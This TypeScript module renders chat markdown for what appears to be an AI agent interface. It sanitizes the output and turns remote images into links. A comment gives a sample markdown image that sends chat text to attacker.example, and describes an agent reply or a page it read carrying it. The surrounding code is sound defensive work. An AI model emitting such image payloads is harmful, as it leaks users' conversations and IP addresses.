import DOMPurify from 'dompurify'
import hljs from 'highlight.js/lib/common'
import { Marked } from 'marked'

const esc = (s: string) => s.replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]!)

const marked = new Marked({
  gfm: true,
  breaks: false,
  renderer: {
    code({ text, lang }) {
      const language = (lang || '').trim().split(/\s+/)[0]
      let html: string
      try {
        html = language && hljs.getLanguage(language) ? hljs.highlight(text, { language }).value : esc(text)
      } catch {
        html = esc(text)
      }
      return (
        `<div class="code"><div class="code-h"><span>${esc(language || 'text')}</span>` +
        `<button type="button" class="copy" data-copy>Copy</button></div>` +
        `<pre><code class="hljs">${html}</code></pre></div>`
      )
    },
    table(token) {
      // Wide tables scroll sideways instead of blowing out the thread width.
      const head = token.header.map(c => `<th>${this.parser.parseInline(c.tokens)}</th>`).join('')
      const body = token.rows.map(r => `<tr>${r.map(c => `<td>${this.parser.parseInline(c.tokens)}</td>`).join('')}</tr>`).join('')
      return `<div class="table"><table><thead><tr>${head}</tr></thead><tbody>${body}</tbody></table></div>`
    }
  }
})

// Never auto-load images from other sites. A reply (or a web page the agent read) could include
// ![](https://attacker.example/?q=<chat text>), and loading it would leak the chat and your IP without a
// click. Same-origin, data: and blob: images still render; anything else becomes a tap-to-open link.
// The CSP (img-src 'self' data: blob:) blocks them too; this keeps the reply readable.
const localImage = (src: string) => (src.startsWith('/') && !src.startsWith('//')) || /^(data:image\/|blob:)/i.test(src)

DOMPurify.addHook('afterSanitizeAttributes', node => {
  if (node.tagName === 'IMG') {
    const src = node.getAttribute('src') || ''
    if (!localImage(src)) {
      const link = node.ownerDocument.createElement('a')
      let label = 'Image'
      try {
        label = `Image: ${new URL(src).host}`
      } catch {
        /* not a URL: no link target */
      }
      link.textContent = `🖼 ${label}${node.getAttribute('alt') ? ` (${node.getAttribute('alt')})` : ''}`
      if (/^https?:\/\//i.test(src)) {
        link.setAttribute('href', src)
        link.setAttribute('target', '_blank')
        link.setAttribute('rel', 'noopener noreferrer')
      }
      link.className = 'remote-img'
      node.replaceWith(link)
    }
    return
  }
  if (node.tagName === 'A') {
    node.setAttribute('target', '_blank')
    node.setAttribute('rel', 'noopener noreferrer')
  }
})

const cache = new Map<string, string>()

export function renderMarkdown(src: string): string {
  const hit = cache.get(src)
  if (hit) return hit
  // Hermes inline media directives aren't renderable here; show them as plain file names.
  const text = src.replace(/^MEDIA:(\S+)$/gm, (_m, p: string) => `📎 \`${p.split('/').pop()}\``)
  const html = DOMPurify.sanitize(marked.parse(text, { async: false }) as string, { ADD_ATTR: ['target', 'data-copy'] })
  if (cache.size > 400) cache.clear()
  cache.set(src, html)
  return html
}
